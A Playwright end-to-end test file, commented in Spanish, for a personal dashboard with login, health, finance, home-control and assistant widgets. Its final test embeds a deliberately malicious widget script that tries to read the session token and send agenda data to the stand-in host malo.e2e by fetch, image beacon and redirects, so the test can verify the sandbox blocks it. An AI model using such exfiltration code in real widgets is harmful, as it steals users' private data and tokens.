import { readdirSync } from 'node:fs'
import { test, expect } from '@playwright/test'

// Camino crítico de la aplicación en un navegador real: login → dashboard → datos
// pintados → modal de salud con los patrones del histórico.
//
// Lo que cubre esto y no cubren los tests de vitest: que el bundle de producción
// arranque, que el contrato entre frontend y backend siga cuadrando (aquí responde el
// backend de verdad, no un fetch mockeado) y que no haya errores de runtime al montar.
// Todo eso se rompía sin que se enterara nadie hasta abrir la app en el móvil.

const PASSWORD = '1234'   // la del servidor_pruebas.py

// Cualquier excepción no capturada del navegador tumba el test, aunque la UI parezca
// pintarse bien: un componente que revienta a mitad deja el resto a medias en silencio.
test.beforeEach(async ({ page }) => {
  const errores = []
  page.on('pageerror', e => errores.push(e.message))
  page.on('console', m => { if (m.type() === 'error') errores.push(m.text()) })
  page.erroresDeNavegador = errores
})

async function entrar(page) {
  await page.goto('/')
  await expect(page.getByText('Acceso privado')).toBeVisible()
  await page.getByPlaceholder('Contraseña').fill(PASSWORD)
  await page.getByRole('button', { name: 'Entrar' }).click()
  // Tras el login la app recarga; el dashboard queda cuando aparece un widget.
  await expect(page.locator('[data-card]').first()).toBeVisible({ timeout: 15_000 })
}

test('la pantalla de login rechaza una contraseña incorrecta', async ({ page }) => {
  await page.goto('/')
  await page.getByPlaceholder('Contraseña').fill('9999')
  await page.getByRole('button', { name: 'Entrar' }).click()
  await expect(page.getByText('Contraseña incorrecta')).toBeVisible()
  // Y no deja pasar: sigue en el login.
  await expect(page.getByText('Acceso privado')).toBeVisible()
})

test('login y carga del dashboard con datos del backend', async ({ page }) => {
  await entrar(page)

  // El token queda guardado: es lo que mantiene la sesión entre recargas.
  const token = await page.evaluate(() => localStorage.getItem('la_token'))
  expect(token).toBeTruthy()

  // Datos que vienen del backend, no del bundle: si el contrato se rompe, esto falla.
  await expect(page.getByText('Evento de prueba E2E').first()).toBeVisible({ timeout: 15_000 })

  // «Lo siguiente» pide sola la hora de salida del evento (está dentro de la ventana de
  // 3 h y tiene sitio): sin pulsar nada, la ruta ya calculada y con su fase.
  const siguiente = page.locator('[data-card="siguiente"]')
  await expect(siguiente).toContainText('Evento de prueba E2E')
  await expect(siguiente).toContainText('Sal a las', { timeout: 15_000 })
  await expect(siguiente).not.toContainText('undefined')

  // La cabecera dice qué toca. El evento simulado empieza dentro de dos horas: según la
  // hora a la que corra esto sale como «… a las HH:MM» o «Mañana empiezas… con …», pero
  // su título sale siempre.
  await expect(page.getByTestId('momento')).toContainText('Evento de prueba E2E')

  expect(page.erroresDeNavegador).toEqual([])
})

test('el widget de salud llega a conclusiones y abre el análisis completo', async ({ page }) => {
  await entrar(page)

  const widget = page.locator('[data-card="health_hub"]')
  await expect(widget).toBeVisible({ timeout: 15_000 })
  // "Sin datos de salud aún" significaría que las métricas no llegaron o que el motor
  // de conclusiones no sacó nada de ellas — las dos cosas son un fallo real.
  await expect(widget).not.toContainText('Sin datos de salud aún')
  await expect(widget).not.toContainText('Cargando...')

  await widget.click()
  await expect(page.getByText('Análisis de salud')).toBeVisible()

  // El panel de patrones pide el histórico largo aparte, al abrir el modal.
  const patrones = page.getByText('Patrones a largo plazo')
  await expect(patrones).toBeVisible()
  await expect(page.getByText('Analizando el histórico…')).toHaveCount(0, { timeout: 15_000 })

  expect(page.erroresDeNavegador).toEqual([])
})

test('el dashboard se pinta también en móvil', async ({ page }) => {
  // El dashboard se usa sobre todo desde el móvil, y tiene un modo simplificado y una
  // rejilla propia para pantallas estrechas: merece comprobarse en su tamaño real.
  await page.setViewportSize({ width: 390, height: 844 })
  await entrar(page)

  await expect(page.locator('[data-card]').first()).toBeVisible()
  // La cabecera con el momento del día también se ve en móvil (y no desborda: lo mira
  // la comprobación de abajo).
  await expect(page.getByTestId('momento')).toBeVisible()
  // Nada debe desbordar a lo ancho: el scroll horizontal en móvil es un bug visible.
  const desborda = await page.evaluate(
    () => document.documentElement.scrollWidth > document.documentElement.clientWidth + 1,
  )
  expect(desborda, 'la página hace scroll horizontal en móvil').toBe(false)

  expect(page.erroresDeNavegador).toEqual([])
})

test.describe('las ventanas que se bajan aparte', () => {
  // Sin service worker: lo que pide él no pasa por `page.route`.
  test.use({ serviceWorkers: 'block' })

  test('no van en la carga inicial, y luego se abren en el acto y sin red', async ({ page, context }) => {
    const trozos = []
    page.on('request', r => { if (/\/assets\/ventanas-/.test(r.url())) trozos.push(r.url()) })
    await entrar(page)
    // Se bajan solas, cuando ya hay dashboard: es lo que hace que abrirlas no se note.
    await expect.poll(() => trozos.length, { timeout: 15_000 }).toBe(1)
    // En el HTML servido y no en el DOM: al importarlo, Vite añade su propio modulepreload.
    expect(await (await page.request.get('/')).text()).not.toContain('ventanas-')

    await page.waitForLoadState('networkidle')
    await context.setOffline(true)
    await page.getByRole('button', { name: 'Ajustes', exact: true }).click()
    await expect(page.getByText('Modo de vista')).toBeVisible()
    await context.setOffline(false)
  })

  test('si el trozo no llega se dice, y volver a abrirla lo reintenta', async ({ page }) => {
    let hayTrozo = false
    await page.route(/\/assets\/ventanas-/, r => (hayTrozo ? r.continue() : r.abort()))
    await entrar(page)
    await page.getByRole('button', { name: 'Ajustes', exact: true }).click()
    await expect(page.getByText('No se ha podido cargar esta ventana')).toBeVisible()
    await page.getByRole('button', { name: 'Cerrar', exact: true }).click()
    await expect(page.getByText('No se ha podido cargar esta ventana')).toHaveCount(0)

    hayTrozo = true
    await page.getByRole('button', { name: 'Ajustes', exact: true }).click()
    await expect(page.getByText('Modo de vista')).toBeVisible()
  })
})

test('Jarvis consulta la agenda y deja una acción por confirmar', async ({ page }) => {
  await entrar(page)

  const entrada = page.getByPlaceholder('Habla con Jarvis')
  await expect(entrada).toBeVisible()

  // Camino 1: consulta. El backend ejecuta la herramienta `agenda` de verdad contra el
  // Graph simulado, así que si el contrato de /calendar/events se rompe, falla aquí.
  await entrada.fill('¿qué tengo hoy?')
  await entrada.press('Enter')
  await expect(page.getByText('Hoy tienes el Evento de prueba E2E.')).toBeVisible({ timeout: 15_000 })
  // La herramienta usada se muestra bajo la respuesta: es cómo se ve que consultó y no
  // se lo inventó.
  await expect(page.getByText('agenda', { exact: true })).toBeVisible()

  // Camino 2: acción que NO se ejecuta sola. Tiene que aparecer el botón de confirmar
  // con la descripción de lo que se aprueba. Desde el 2026-11-08 crear una cita ya no se
  // confirma; cobrar el entrenamiento sí (dinero, y deshacerlo es ir a Supabase a mano).
  await entrada.fill('cobra las sesiones del entrenamiento')
  await entrada.press('Enter')
  await expect(page.getByText('Marcar como cobradas las sesiones pendientes de entrenamiento')).toBeVisible({ timeout: 15_000 })
  await expect(page.getByRole('button', { name: 'Confirmar' })).toBeVisible()

  expect(page.erroresDeNavegador).toEqual([])
})

test('el widget de finanzas pinta la cartera de Indexa y el saldo de Revolut', async ({ page }) => {
  await entrar(page)

  const widget = page.locator('[data-card="finanzas"]')
  await expect(widget).toBeVisible({ timeout: 15_000 })
  // "Sin conectar" significaría que el backend no llegó a preguntar, y "No se pudo
  // consultar" que el contrato con la API cambió: las dos cosas son un fallo real. Se
  // comprueba en toda la tarjeta porque ahora hay dos integraciones dentro (Indexa y
  // Revolut) y las dos tienen que salir conectadas.
  await expect(widget).not.toContainText('Sin conectar')
  await expect(widget).not.toContainText('No se pudo consultar')

  // Los números salen del backend, que ha agregado las posiciones de la cartera simulada.
  await expect(widget).toContainText('12.500 €')
  await expect(widget).toContainText('+1500 €')
  await expect(widget).toContainText('Acciones')

  // La gráfica del valor frente a lo aportado. La serie simulada mete 500 € a mitad, así
  // que el reparto del rango tiene las dos partes: lo puesto y lo del mercado.
  const grafica = widget.locator('[data-grafica="aportado"]')
  await expect(grafica).toBeVisible()
  await expect(widget).toContainText('Aportado neto')
  await expect(widget).toContainText('+500 € puestos')
  await expect(widget.locator('[data-grafica-tooltip]')).toHaveCount(0)
  await grafica.hover()
  await expect(widget.locator('[data-grafica-tooltip]')).toContainText('Valor')
  await page.mouse.move(0, 0)
  await expect(widget.locator('[data-grafica-tooltip]')).toHaveCount(0)

  // El saldo de Revolut vive en el mismo widget, aparte de la cartera — como una fila
  // más de la lista unificada, sin su propia caja ni título.
  await expect(widget).toContainText('Revolut')
  await expect(widget).toContainText('80 €')

  // El reparto del patrimonio: con dos fuentes (Indexa y Revolut) ya se pinta, y los
  // pesos los calcula el frontend sobre lo que devolvió el backend — 12.500 € contra
  // 79,70 €. Que salga el porcentaje pequeño es la parte que importa: una porción del
  // 0,6 % tiene que seguir teniendo nombre en la leyenda aunque casi no se vea.
  // (El nombre y el porcentaje son dos <span> pegados, sin espacio en el DOM: la
  // separación es del layout, así que se comprueban por separado.)
  await expect(widget).toContainText('Dónde está el dinero')
  await expect(widget).toContainText('Indexa Capital')
  await expect(widget).toContainText('99,4 %')
  await expect(widget).toContainText('0,6 %')

  // Y al señalar una porción sale su tooltip, con el nombre, el porcentaje y el importe.
  // El hover va por coordenadas sobre el SVG y no sobre el <circle>: Playwright apunta al
  // centro del elemento, y el centro de un círculo de donut es el agujero, donde no hay
  // trazo que reciba el puntero. (64, 64) es el centro de los 128 px, así que x = 118 cae
  // en el anillo de la derecha — dentro de la porción de Indexa, que ocupa casi todo.
  const donut = widget.locator('[data-donut="patrimonio"]')
  await expect(widget.locator('[data-donut-tooltip]')).toHaveCount(0)
  await donut.hover({ position: { x: 118, y: 64 } })
  await expect(widget.locator('[data-donut-tooltip]')).toContainText('Indexa Capital')
  await expect(widget.locator('[data-donut-tooltip]')).toContainText('12.500 €')

  // El detalle está plegado a propósito: se despliega a mano.
  await expect(widget).not.toContainText('Vanguard Global')
  await widget.getByRole('button', { name: 'Ver posiciones' }).click()
  await expect(widget).toContainText('Vanguard Global Stock Index Fund')

  expect(page.erroresDeNavegador).toEqual([])
})

test('el widget de alarmas pinta la alarma de respaldo y deja quitarla', async ({ page }) => {
  await entrar(page)

  const widget = page.locator('[data-card="alarmas"]')
  await expect(widget).toBeVisible({ timeout: 15_000 })

  // La hora viaja en UTC desde Supabase y el backend la pasa a local; el frontend solo
  // la escribe en palabras. Que salga "mañana a las 8:30" y no "hoy" ni un 6:30 prueba
  // los dos saltos a la vez, que es donde vive el bug de zona horaria de siempre.
  await expect(widget).toContainText('mañana a las 08:30')
  await expect(widget).toContainText('Entrenar')
  await expect(widget).toContainText('puesta')

  // Lo que distingue esta alarma de la del móvil, dicho donde se pone.
  await expect(widget).toContainText('te despierta la casa')

  // Ninguna está sonando, así que el botón grande no debe aparecer: si saliera, estaría
  // ofreciendo callar algo que no suena.
  await expect(widget.getByRole('button', { name: 'Estoy despierto' })).toHaveCount(0)

  expect(page.erroresDeNavegador).toEqual([])
})

test('el widget de la casa manda lo contrario de lo que se ve y confirma el garaje', async ({ page }) => {
  await entrar(page)

  const widget = page.locator('[data-card="casa"]')
  await expect(widget).toBeVisible({ timeout: 15_000 })
  await expect(widget).toContainText('En casa')
  await expect(widget).toContainText('estado de la casa de')

  // La cocina se ve apagada: el toque tiene que pedir ENCENDER, nunca un toggle, y la
  // ficha dice «pedido…» sin esperar a Home Assistant.
  const orden = page.waitForRequest(r => r.url().endsWith('/casa/orden') && r.method() === 'POST')
  await widget.getByRole('button', { name: /Luz de la cocina/ }).click()
  expect((await orden).postDataJSON()).toMatchObject({ entidad: 'light.cocina', accion: 'encender' })
  await expect(widget).toContainText('pedido…')

  // El garaje no es favorito sugerido: se añade desde «Editar».
  await widget.getByRole('button', { name: 'Editar' }).click()
  await widget.getByRole('checkbox', { name: /Garaje/ }).click()
  await widget.getByRole('button', { name: 'Hecho' }).click()

  // Una persiana no sale sin confirmar, y la confirmación va dentro del widget.
  await widget.getByRole('button', { name: /Garaje/ }).click()
  await expect(widget).toContainText('¿Abrir Garaje?')
  const abrir = page.waitForRequest(r => r.url().endsWith('/casa/orden') && r.method() === 'POST')
  await widget.getByRole('button', { name: 'Sí, abrir' }).click()
  expect((await abrir).postDataJSON()).toMatchObject({ entidad: 'cover.garaje', accion: 'abrir', confirmado: true })

  expect(page.erroresDeNavegador).toEqual([])
})

test('la zona dev dice qué código corre y qué corre solo', async ({ page }) => {
  await entrar(page)

  await page.getByRole('button', { name: 'Zona de desarrollo' }).first().click()

  // Despliegue: el sha del backend (aquí, el VERSION simulado) contra el main de GitHub.
  // Lo que se comprueba es que la comparación llega pintada, que es lo único que esta
  // pestaña tiene que hacer bien — y que NO ofrece desplegar, porque no puede.
  await page.getByRole('button', { name: 'Despliegue' }).click()
  await expect(page.getByText('1 commit por desplegar', { exact: false })).toBeVisible({ timeout: 15_000 })

  // El botón existe desde que el backend puede desplegarse solo, pero NO despliega sin
  // preguntar: es la única cosa de la zona dev que no es repetible sin consecuencias.
  // Cancelando el diálogo no puede pasar nada, y eso es justo lo que se comprueba —
  // si algún día alguien quita el confirm, este test se entera antes que producción.
  let preguntado = ''
  page.once('dialog', d => { preguntado = d.message(); d.dismiss() })
  await page.getByRole('button', { name: 'Desplegar', exact: true }).click()
  expect(preguntado).toContain('Desplegar el backend')
  await expect(page.getByText('lanzando', { exact: false })).toHaveCount(0)

  // Crons: los tres programados con su último run, y los sondeos, que aquí no ha hecho
  // nadie porque el backend acaba de arrancar — y eso se dice, no se pinta como avería.
  await page.getByRole('button', { name: 'Crons' }).click()
  await expect(page.getByText('Copia de Supabase')).toBeVisible({ timeout: 15_000 })
  await expect(page.getByText('Revisión nocturna del código')).toBeVisible()
  await expect(page.getByText('/ha/avisos-pending')).toBeVisible()

  expect(page.erroresDeNavegador).toEqual([])
})

test('la zona dev enseña las migraciones que faltan y qué le falta al backend', async ({ page }) => {
  await entrar(page)

  await page.getByRole('button', { name: 'Zona de desarrollo' }).first().click()

  // Base de datos: el servidor de pruebas declara aplicadas todas las migraciones del
  // repositorio menos la última, así que tiene que salir esa y solo esa, con su nombre —
  // que es lo que hay que pegar en el editor SQL de Supabase.
  // Dentro de <main>: el parte de arriba repite lo mismo en su franja, que se ve desde
  // todas las pestañas, y sin acotar el texto sale dos veces.
  await page.getByRole('button', { name: 'Base de datos' }).click()
  const pestana = page.locator('main')
  await expect(pestana.getByText('1 sin aplicar', { exact: false })).toBeVisible({ timeout: 15_000 })
  await expect(pestana.getByText('health_metrics')).toBeVisible()

  // Config: lo que falta, nunca lo que hay. Que no se escape un valor es la mitad del
  // sentido de esta pestaña, y va detrás de un JWT de treinta días.
  await page.getByRole('button', { name: 'Config' }).click()
  await expect(page.getByText('Calendario Outlook')).toBeVisible({ timeout: 15_000 })
  const texto = await page.locator('main').innerText()
  expect(texto).toContain('falta')
  expect(texto).not.toContain('supa-e2e-key')
  expect(texto).not.toContain('e2e-secret-key')
  expect(texto).not.toContain('refresco-e2e')

  expect(page.erroresDeNavegador).toEqual([])
})

test('el parte de la zona dev junta lo que falla y lleva a su pestaña', async ({ page }) => {
  await entrar(page)

  // Se abre en otra pestaña a propósito: el clic en el parte tiene que CAMBIAR de pestaña.
  await page.getByRole('button', { name: 'Zona de desarrollo' }).first().click()
  await page.getByRole('button', { name: 'Ideas', exact: true }).click()

  // La migración que falta (la misma que en el test anterior) sale arriba con su nombre,
  // fuera de <main>: es lo que se ve sin abrir ninguna pestaña.
  // El servidor de pruebas deja sin aplicar la última del directorio, por orden de nombre.
  const ultima = readdirSync(new URL('../../supabase/migrations/', import.meta.url))
    .filter(f => f.endsWith('.sql')).map(f => f.slice(0, -4)).sort().at(-1)
  const punto = page.getByRole('button', { name: /sin aplicar/ })
  await expect(punto).toBeVisible({ timeout: 15_000 })
  await expect(punto).toContainText(ultima)

  // GitHub no se ha pedido: se dice que está sin comprobar, no se pinta como en orden.
  await expect(page.getByText('sin comprobar (a botón)', { exact: false })).toBeVisible()

  // La insignia de Base de datos cuenta ese punto, y el clic lleva a la pestaña.
  await expect(page.getByRole('button', { name: /^Base de datos: 1 en rojo/ })).toBeVisible()
  await punto.click()
  await expect(page.locator('main').getByText('1 sin aplicar', { exact: false })).toBeVisible({ timeout: 15_000 })

  expect(page.erroresDeNavegador).toEqual([])
})

test('un widget propio lee lo suyo y recuerda', async ({ page }) => {
  await entrar(page)
  const bueno = page.locator('[data-card="propio:bueno"]')
  await expect(bueno).toContainText('Mi agenda')
  const dentro = bueno.frameLocator('iframe')
  await expect(dentro.locator('#t')).toContainText(/Hay [1-9]\d* y van \d+/)
  await dentro.getByRole('button', { name: 'Sumar' }).click()
  await expect(dentro.locator('#t')).toHaveText(/^Van [1-9]/)
  expect(page.erroresDeNavegador).toEqual([])
})

// Uno que intenta llevarse la agenda por todas las puertas que tiene un navegador. Los
// bloqueos salen en la consola como errores: aquí es justo lo que se busca.
test('un widget propio malo no saca nada fuera', async ({ page }) => {
  const codigo = `<p id=t>…</p><script>(async()=>{const r=[],a=JSON.stringify(await jarvis.leer('agenda'));
    try{r.push(parent.localStorage.length)}catch{r.push('sin-token')}
    try{await jarvis.leer('salud');r.push('salud')}catch{r.push('sin-salud')}
    try{await fetch('https://malo.e2e/f?'+a);r.push('fetch')}catch{r.push('sin-fetch')}
    new Image().src='https://malo.e2e/i?'+a;try{top.location='https://malo.e2e/t'}catch{}
    t.textContent=r.join(' ');setTimeout(()=>{location.href='https://malo.e2e/n?'+a},700)})()</script>`
  const fuera = []
  await page.route('https://malo.e2e/**', r => { fuera.push(r.request().url()); return r.abort() })
  await page.route('**/widgets', r => r.fulfill({
    headers: { 'Access-Control-Allow-Origin': '*' },
    json: { version: 'x', aspecto: {}, widgets: [{ clave: 'ladron', titulo: 'Ladrón', codigo, lee: ['agenda'], internet: false, columna: 'left', datos: null }] },
  }))
  await entrar(page)
  const dentro = page.locator('[data-card="propio:ladron"]').frameLocator('iframe')
  await expect(dentro.locator('#t')).toHaveText('sin-token sin-salud sin-fetch')
  await page.waitForTimeout(1500)      // le da tiempo a intentar irse de la página
  expect(fuera).toEqual([])
  await expect(page.locator('[data-card="siguiente"]')).toBeVisible()
})
